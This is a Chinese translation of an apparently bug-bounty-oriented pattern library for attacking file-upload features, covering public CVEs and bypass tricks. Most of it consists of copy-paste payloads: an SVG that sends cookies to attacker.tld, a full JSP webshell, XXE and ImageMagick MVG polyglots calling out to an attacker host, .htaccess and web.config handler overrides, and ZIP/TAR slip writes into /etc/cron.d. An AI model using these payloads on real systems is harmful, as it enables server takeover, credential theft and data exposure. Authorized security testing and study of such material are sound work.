> 简体中文参考译本，与英文原文不一致时以英文原文为准。英文原文：[docs/disclosed-reports/hunt-file-upload.md](../../disclosed-reports/hunt-file-upload.md)

# hunt-file-upload — 模式库

> `hunt-file-upload` 背后的模式与可验证公开示例。操作者级参考，并非完整枚举。引用的示例是广泛讨论的公开案例，任何读者都能搜索并验证；未引用的模式是来自公开漏洞赏金披露、CVE、OWASP 指南和会议研究的一般操作者知识。

当上传的产物被*执行*（RCE）、_在脚本上下文中渲染_（存储型 XSS）、_被下游工具解析_（通过图像处理器实现 XXE / SSRF / RCE），或*逃逸出预期目录*（路径遍历、ZIP slip、符号链接）时，文件上传才有回报。下面的模式将攻击组织为四个主要影响通道——服务端执行、浏览器端执行、归档逃逸和解析器端执行——并记录在现代目标中反复出现的特定绕过技巧。每个 payload 都可直接复制粘贴；每个验证步骤都展示什么具体信号能证明漏洞。

## 引用的公开示例

### ImageTragick (CVE-2016-3714)

- **来源：** 2016 年五月公开披露的多个 ImageMagick 漏洞，发现者（Stewie）将其命名为 "ImageTragick"。CVE-2016-3714 是经典的 RCE 条目；配套 CVE 涉及文件读取、SSRF 和其他命令执行汇聚点。来自 Red Hat、Debian 和 ImageMagick 维护者的公开公告。
- **模式形态：** ImageMagick 的 MVG（Magick Vector Graphics）和 MSL（Magick Scripting Language）解析器接受攻击者控制的命令。一个伪装成图像的特别构造文件（具有 JPEG/PNG/GIF 的正确 magic bytes，但包含 MVG 内容）在被 ImageMagick 处理时会执行任意 shell 命令。经典 payload `push graphic-context\nencoding "UTF-8"\nimage Over 0,0 0,0 'url(https://attacker.tld/x)'\npop graphic-context` 会触发服务器发出出站 HTTP 请求。
- **关键技巧：** 漏洞存在于 _delegate_ 机制中——ImageMagick 根据文件内容调用外部程序（ghostscript、mvg 解析器）。magic-byte 验证不能提供保护，因为文件确实是有效图像*并且*是有效 MVG。修复需要要么在 `policy.xml` 中禁用受影响的 delegate，要么升级到修复后的 ImageMagick。
- **重要性：** ImageMagick 出现在每一条照片处理、头像、缩略图和报告生成流水线上。这类漏洞——"第三方工具以意外权限处理上传内容"——在 ghostscript（PostScript 文件 → RCE）、LibreOffice（DOCX → RCE）、ffmpeg（HLS 播放列表 → SSRF）和 exiftool 中反复出现。遇到任何带下游处理的上传功能的操作者，在将其归类为 Low 之前应测试 polyglot/delegate 类别。

### Sam Thomas — "这是一个 PHP 反序列化漏洞，Jim，但不是我们熟知的那种"（Black Hat USA 2018）

- **来源：** Sam Thomas，Black Hat USA 2018 演讲。该研究确立了 `phar://` 流包装器攻击：只要流感知函数（`file_exists`、`fopen`、`file_get_contents`、`is_file`、`md5_file` 等）引用 `phar://` URL，PHP 就会自动反序列化 Phar 归档的元数据。
- **模式形态：** 攻击者上传伪装成图像的 Phar 文件（在 Phar 结构前加上正确的 JPEG/PNG magic bytes——PHP 在读取元数据时不验证文件扩展名，它会扫描 Phar 标记）。应用随后通过流感知函数引用上传的文件。PHP 反序列化 Phar 元数据，实例化攻击者选择的类；如果任何可达类具有 `__destruct` 或 `__wakeup` 魔术方法并能到达汇聚点，攻击者就实现 RCE。
- **关键技巧：** 该攻击不需要显式调用 `unserialize()`。触发器是*任何*触及 `phar://` 路径的 PHP 函数，包装器会被透明调用。流感知函数在 PHP 代码中无处不在——图像处理、文件存在检查、哈希计算。
- **重要性：** 许多 PHP 应用挺过了十年的 `unserialize` 审计，但仍可通过 Phar 包装器受攻击。该模式是"上传 polyglot Phar/JPEG，然后对上传文件路径触发流操作"。修复已进入 PHP 8.0（禁用自动反序列化），但遗留的 PHP 7.x 部署仍很普遍。

### Apache mod_cgi `.htaccess` 上传模式（多 CVE 类别）

- **来源：** 多年间多个 Apache HTTPD 安全公告和赏金披露记录了相同模式。Apache HTTP Server 文档明确警告用户控制的 `.htaccess` 文件。在共享主机和 CMS 上传功能中反复出现。
- **模式形态：** Web 应用允许上传任意文件类型，包括 `.htaccess`。攻击者上传包含 `AddType application/x-httpd-php .png`（或 `AddHandler` 指令）的 `.htaccess` 到此前静态提供图像的目录。下一次图像上传（例如包含 PHP 源码的 `shell.png`）在请求时就会被 mod_php 执行。
- **关键技巧：** 漏洞不在上传验证本身——而在按目录的配置覆盖。审计上传功能的操作者应始终测试 `.htaccess` 是否被接受，以及上传目录是 `AllowOverride None`（安全）还是 `AllowOverride All`（不安全）。
- **重要性：** Apache + PHP 共享主机部署在企业遗留主机和中端 CMS 平台（较旧的 WordPress 托管、Drupal 站点、自定义 PHP 应用）上仍很常见。一次 `.htaccess` 上传就把无害的图像上传功能变成 RCE。

### CVE-2017-12615 / CVE-2017-12617 — Tomcat PUT 方法 RCE

- **来源：** Apache Tomcat 安全公告，2017 年九至十月。CVE-2017-12615（Windows）和 CVE-2017-12617（Linux）。列入 CISA 的已知被利用漏洞目录。
- **模式形态：** 启用 HTTP PUT 的 Apache Tomcat（DefaultServlet 配置中的 `readonly=false`）接受通过 PUT 的文件上传。验证器拒绝 `.jsp` 扩展名，但攻击者通过向文件名追加 `/` 绕过：`PUT /shell.jsp/ HTTP/1.1`。Tomcat 的文件系统层去掉尾随斜杠并存储 `shell.jsp`，随后该文件可执行。
- **关键技巧：** 绕过利用了验证层（看到 `shell.jsp/`）与存储层（看到 `shell.jsp`）之间的规范化不一致。同样的形态——验证器和存储者对规范文件名的看法不一致——在不同产品的许多 CVE 条目中反复出现。
- **重要性：** Tomcat 无处不在。对于任何发现启用 PUT 的操作者，该 CVE 提供了可验证的引用。内部工具类 Tomcat 实例仍经常带有 `readonly=false`。

## 已披露的 HackerOne 报告（已获赏金示例）

此类赏金已支付的公开披露，在以上研究/CVE 依据之上。目标已泛化；每个都链接其来源。

### 无限制上传 → webshell / 存储型脚本

- **来源：** 跨多个项目披露（<https://hackerone.com/reports/748903>, <https://hackerone.com/reports/1890284>, <https://hackerone.com/reports/3589247>）。
- **模式形态：** 端点接受可执行或活动内容文件（php/jsp/svg/html），没有扩展名/内容类型/magic-byte 验证，并从会渲染它的路径提供 → RCE 或存储型 XSS。
- **关键技巧：** 上传适合应用的 payload（带脚本的 svg、polyglot、双扩展名、null-byte、内容类型不匹配）并获取存储的 URL。确认执行/渲染，而不仅仅是接受。检查提供的 `Content-Type` 和路径。
- **重要性：** 取决于提供上下文，直接 RCE（服务端执行）或存储型 XSS（svg/html）——严重性最高的上传结果。

### 任意文件写入 / 上传路径遍历

- **来源：** 跨多个项目披露（<https://hackerone.com/reports/583184>, <https://hackerone.com/reports/3780695>）。
- **模式形态：** 文件名或路径参数未清理，使上传能写入预期目录之外（遍历），或数据库/引擎原语（`INTO OUTFILE`）将攻击者内容写入磁盘 → 覆盖/RCE。
- **关键技巧：** 向文件名/路径字段注入 `../` 序列和绝对路径；测试从应用可达的任何服务端写入原语。确认文件落在遍历后的路径。
- **重要性：** 以服务账户身份写文件 → 配置覆盖、webshell 投放、权限提升。通常是 Critical。

---

## 模式库

### 扩展名允许列表上的大小写敏感性绕过

- **怀疑情形：** 服务器针对大小写敏感的阻止列表验证扩展名（`if ext == ".php": reject`）。
- **测试：** 上传 `shell.PHP`、`shell.Php`、`shell.pHp`。Linux 文件系统区分大小写，但 PHP-FPM / mod_php 通常以不区分大小写的方式分派。
- **验证：** 获取上传的文件。如果响应显示 PHP 执行输出（而非原始源码），绕过成功。
- **赏金级别依据：** 在面向公网的服务器上实现执行时为 Critical。

### 双扩展名技巧

- **怀疑情形：** 服务器只验证*最后*一个扩展名或只验证*第一个*扩展名。
- **测试：** 上传 `shell.php.jpg`（只验证末尾的验证器：看到 `.jpg`，接受；基于内部扩展名的 `AddHandler` 的 Apache mod_php 可能执行）。或 `shell.jpg.php`（只验证开头的验证器：看到 `.jpg`，接受；服务器按 PHP 执行）。
- **验证：** 获取上传的文件。如果 PHP 执行，绕过确认。
- **赏金级别依据：** Critical。

### 替代 PHP 扩展名

- **怀疑情形：** 阻止列表只丢弃 `.php`。
- **测试：** 尝试 `.phar`、`.pht`、`.phtml`、`.php5`、`.php7`、`.phps`、`.phtm`、`.inc`。大多数 PHP 安装默认执行所有这些。
- **验证：** 获取并观察执行。
- **赏金级别依据：** Critical。

### 空字节截断（遗留 PHP < 5.3）

- **怀疑情形：** 目标运行古老 PHP。验证器在未清理的情况下将扩展名拼接到文件名。
- **测试：** 上传 `shell.php%00.jpg`。较旧的 PHP 在空字节处截断，保存为 `shell.php`；验证器看到 `.jpg` 并接受。
- **验证：** 获取 `shell.php`——执行。
- **赏金级别依据：** Critical，但仅在遗留目标上。

### Content-Type 头欺骗

- **怀疑情形：** 服务器通过检查请求的 `Content-Type` 头而非文件的 magic bytes 来验证上传的 MIME。
- **测试：** 在 multipart 部分中以 `Content-Type: image/jpeg` 上传 PHP 源码。
- **验证：** 获取——执行。
- **赏金级别依据：** Critical。

### Magic-byte polyglot（图像 + PHP）

- **怀疑情形：** 验证器检查 magic bytes 但忽略尾随内容。
- **测试：** 在 PHP 源码前添加有效的 JPEG 头（`FF D8 FF E0 ...`）或 GIF 头（`GIF89a`）。保存为 `shell.php`（或任何替代 PHP 扩展名）。
- **验证：** 获取——尽管有有效图像头，PHP 仍执行。ImageMagick / 基于 GD 的验证器仍会被绕过，因为文件确实包含有效图像段加 PHP 源码。
- **赏金级别依据：** Critical。

### 带嵌入 JavaScript 的 SVG（存储型 XSS）

- **怀疑情形：** 头像/个人资料图像上传接受 SVG 并以 `Content-Type: image/svg+xml` 提供。
- **测试：** 上传：
  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <svg xmlns="http://www.w3.org/2000/svg" onload="fetch('//attacker.tld/x?'+document.cookie)">
    <script>alert(document.domain)</script>
  </svg>
  ```
  以顶级导航方式访问提供的 URL（`https://target/uploads/avatar.svg`）。
- **验证：** 带受害者测试账户 Cookie 的 OOB 回调触发，或文件加载时 `alert` 触发。
- **赏金级别依据：** High 至 Critical，取决于利用链。

### 扩展名为 `.pdf` 或 `.txt` 的 HTML 以 `text/html` 提供

- **怀疑情形：** 服务器根据扩展名查找表确定 Content-Type，但表有缺口。或服务器尊重缺少 `X-Content-Type-Options: nosniff` 的情况并 MIME 嗅探为 HTML。
- **测试：** 上传包含 `<html><script>alert(1)</script></html>` 的 `shell.pdf`。
- **验证：** 浏览器 MIME 嗅探并渲染为 HTML，脚本执行。
- **赏金级别依据：** 链接到 ATO（管理上下文中的存储型 XSS）时为 High。

### ZIP slip — 通过归档文件名的路径遍历

- **怀疑情形：** 应用接受 ZIP/TAR 归档并在服务端解压（插件安装、主题上传、批量导入、备份恢复）。
- **测试：** 构造一个 ZIP，其中包含名为 `../../../../var/www/html/shell.php`（或类似绝对/相对路径）的文件。使用 `zip --symlinks` 或底层 zip 库绕过清理此类路径的工具。
- **验证：** 上传后，检查目标路径中是否有解压出的文件。通过 Web 获取以确认执行。
- **赏金级别依据：** Critical。

### TAR slip / 归档内符号链接

- **怀疑情形：** 应用使用 `tar -xf` 而未使用 `--no-overwrite-dir` 或类似防护措施。
- **测试：** 创建一个 TAR，包含符号链接（`link -> /etc/cron.d/`）和名为 `link/x` 的常规文件。解压会跟随符号链接，将 `x` 写入预期目录外的 `/etc/cron.d/x`。
- **验证：** 文件出现在目标目录；cron 拾取它。
- **赏金级别依据：** Critical。

### `.htaccess` 上传使图像目录中可执行 PHP

- **怀疑情形：** Apache + PHP。上传功能接受任意文件名。上传目录处于 `AllowOverride All`。
- **测试：** 上传包含以下内容的 `.htaccess`：
  ```
  AddType application/x-httpd-php .png
  ```
  然后上传包含 PHP 源码的 `shell.png`。获取 `shell.png`——mod_php 执行。
- **验证：** 响应中出现 PHP 输出。
- **赏金级别依据：** Critical。

### IIS 上的 `web.config` 上传

- **怀疑情形：** IIS 服务器。上传目录接受 `web.config`。
- **测试：** 上传声明了 `.png` 自定义处理程序的 `web.config`。获取此前上传的包含 payload 的 `.png`——处理程序执行它。
- **验证：** payload 在 IIS 应用程序池上下文中运行。
- **赏金级别依据：** Critical。

### Tomcat 的 JSP / WAR 上传

- **怀疑情形：** Java 应用服务器（Tomcat、Jetty、JBoss），文件上传到达作为 webapp 提供的目录。
- **测试：** 上传 `shell.jsp`：
  ```jsp
  <%@ page import="java.util.*,java.io.*"%>
  <% Process p = Runtime.getRuntime().exec(request.getParameter("c")); %>
  <pre><% BufferedReader r=new BufferedReader(new InputStreamReader(p.getInputStream())); String l; while((l=r.readLine())!=null) out.println(l); %></pre>
  ```
  对于向 Tomcat 管理器上传 `.war`（CVE-2017-12615 风格），用 PUT 将 WAR 放到某路径。
- **验证：** 获取 `shell.jsp?c=id`——响应中出现命令输出。
- **赏金级别依据：** Critical。

### IIS 的 `.aspx` 上传

- **怀疑情形：** IIS + ASP.NET。上传接受 `.aspx`。
- **测试：** 上传 ASPX webshell。获取并观察执行。
- **验证：** Webshell 命令输出。
- **赏金级别依据：** Critical。

### 通过 DOCX / XLSX / SVG 上传的 XXE

- **怀疑情形：** 应用使用后端 XML 解析器处理上传的 Office 文档（DOCX、XLSX）、SVG 或其他基于 XML 的格式。
- **测试：** 将 XXE 注入 XML 内容：
  ```xml
  <!DOCTYPE r [<!ENTITY xxe SYSTEM "http://attacker.tld/x">]>
  <root>&xxe;</root>
  ```
  嵌入 DOCX 内的 `word/document.xml`，或直接放入 SVG 文件。
- **验证：** 来自解析服务器的 OOB 回调；或者如果响应反映内容，则通过 `file:///etc/passwd` 实体泄露本地文件。
- **赏金级别依据：** High 至 Critical，取决于可访问哪些文件。

### 用于客户端 XSS 链的 polyglot GIF+JS

- **怀疑情形：** 应用以宽松的 Content-Type 提供上传文件，且 XSS 汇聚点将它们作为 `<script src=...>` 加载。
- **测试：** 创建一个以 `GIF89a/*` 开头的文件（有效 GIF 头，同时也是有效的 JS 注释开头），然后是 JS 代码 `*/=1;alert(document.domain);`。保存为 `x.gif`。
- **验证：** 图像作为 GIF 显示（或无害地失败），但当作为 `<script src="x.gif">` 加载时 JS 执行。
- **赏金级别依据：** 在脚本包含链中可达时为 High。

### ImageMagick MVG polyglot（ImageTragick 类）

- **怀疑情形：** 服务器使用 ImageMagick 处理图像。验证器按 magic bytes 接受。
- **测试：** 上传伪装成 JPEG 的 MVG 文件：
  ```
  push graphic-context
  viewbox 0 0 640 480
  fill 'url(https://attacker.tld/x)'
  pop graphic-context
  ```
  或使用经典命令注入 payload（因 ImageMagick 版本和 policy.xml 而异）。
- **验证：** 图像处理期间来自目标服务器的 OOB 回调。
- **赏金级别依据：** Critical。

### 指向内部文件的符号链接上传

- **怀疑情形：** 服务器接受包含符号链接的上传，且上传目录作为静态内容提供回来。
- **测试：** 创建符号链接（`ln -s /etc/passwd link.txt`）并通过 multipart 表单上传。如果被保留，获取 `link.txt` 将返回 `/etc/passwd` 的内容。
- **验证：** 响应体是所链接的目标文件。
- **赏金级别依据：** High，取决于泄露内容。

---

## 反模式（误报陷阱）

### 文件上传"成功"但未安装解释器

- **表象：** 上传 `shell.php` 成功，文件已存储。操作者声称 RCE。
- **实际情况：** 服务器可能未安装 PHP（纯静态托管、没有 PHP-FPM 的 nginx、S3 支持的文件服务）。没有解释器解析文件，它就只是磁盘上的字节。
- **如何证伪：** 获取上传的文件并检查响应。如果响应显示原始 PHP 源码（`<?php ... ?>` 可见）或 `Content-Type: text/plain`，则文件未执行。改为尝试上传 `<?php phpinfo(); ?>` 并获取——如果出现 `phpinfo()` 输出，RCE 确认；如果出现原始源码，则仅为写入原语。重新归类为"任意文件上传"（Medium）而非 RCE（Critical）。

### SVG XSS 下载而非渲染

- **表象：** 带嵌入脚本的 SVG 上传成功。操作者声称存储型 XSS。
- **实际情况：** 服务器可能以 `Content-Disposition: attachment; filename=...` 提供上传文件，强制浏览器下载而非渲染。目标源中无脚本执行。
- **如何证伪：** 获取 SVG 时检查响应头。如果是 `Content-Disposition: attachment`，降低发现项——通过标准浏览器导航不存在 XSS 链。寻找可能内联渲染 SVG 的单独渲染路径（预览查看器、图像代理）；如果不存在，该漏洞是"SVG 被接受为上传"且没有脚本执行影响。

### 文件名中的路径遍历但服务器之后清理

- **表象：** multipart 文件名 `../../../etc/cron.d/x` 在上传中被接受。操作者声称可任意写入。
- **实际情况：** 大多数上传处理器（multer、Django FileField、Rails ActiveStorage）在写入磁盘前清理文件名，要么去掉路径分隔符，要么生成基于 UUID 的名称，仅将原始文件名保留在元数据中。
- **如何证伪：** 检查磁盘上的存储路径（如果可达）或通过文件列表端点检查。如果文件位于预期上传目录且名称已清理，则遍历失败。如果文件出现在遍历后的路径，通过写入唯一 payload 并从目标路径读取来确认。没有该确认，发现项只是"文件名带有路径字符被接受"——不可利用。

### Polyglot 已上传但从未被解析

- **表象：** Polyglot JPEG/PHP 文件上传成功。操作者假定 RCE。
- **实际情况：** 文件可能以 `Content-Type: image/jpeg` 作为静态内容提供，从未被任何解释器执行。存储不是执行。
- **如何证伪：** 识别*下游消费者*。上传是否由 ImageMagick 处理（通过 ImageTragick 的 RCE）？通过带 mod_php 的 Apache 提供（如果扩展名分派则 RCE）？通过 S3 提供（完全没有执行）？在声称影响前确定消费者。有效发现项是"上传的文件到达*这个特定消费者*，它将其作为代码执行"。没有消费者链接，漏洞是"MIME 验证绕过"（Low 至 Medium）。

### Webshell 已上传但 `disable_functions` 阻止 exec

- **表象：** PHP webshell 上传并执行——`<?php phpinfo(); ?>` 显示 phpinfo 输出。操作者链接到 `system('id')`。
- **实际情况：** `php.ini` 中的 PHP `disable_functions = system,exec,shell_exec,passthru,...` 阻止命令执行。Webshell 可以读取文件并执行 PHP 代码，但不能派生进程。
- **如何证伪：** 首先从 shell 运行 `phpinfo()`。检查 `disable_functions` 和 `open_basedir`。如果两者都锁定执行，准确分类发现项："受 disable_functions 限制的 PHP 代码执行"——仍是高影响（跨 open_basedir 范围的文件读取、进程内代码执行），但区别于完整 shell 访问。在声称 Critical 之前寻找已知的 `disable_functions` 绕过技术（通过 PHP 的邮件头注入、通过 putenv 的 LD_PRELOAD、特定扩展 CVE）。
